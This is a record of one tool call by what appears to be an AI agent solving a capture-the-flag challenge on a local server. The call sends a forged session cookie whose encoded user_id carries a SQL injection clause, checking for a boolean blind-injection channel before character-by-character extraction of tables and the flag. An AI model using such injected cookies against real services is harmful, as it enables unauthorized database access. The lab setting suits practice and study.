# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 用注入session访问dashboard对比真假条件响应差异确认盲注信道

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 若AND '1'='2'的dashboard响应与真条件不同则确认盲注可行","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: session=eyJ1c2VyX2lkIjoiMTAwMzInIEFORCAnMSc9JzIifQ.ahjuRg.Dvn7t2dEUboLlWoBjfyj60w4Trs","keyword":"flag","method":"GET","redirect-times":0,"regexp-match":"(flag\\{|Welcome|John|admin|error)","show-request":"yes","timeout":10,"url":"http://127.0.0.1:32804/dashboard"},"human_readable_thought":"用注入session访问dashboard对比真假条件响应差异确认盲注信道","identifier":"sqli_blind_true_false_check","next_movements":[{"id":"sqli_union_column_enum","op":"done"},{"content":"基于布尔盲注逐字符提取数据库表名/列名及flag内容","id":"sqli_blind_boolean_extract","op":"add"}]}
```

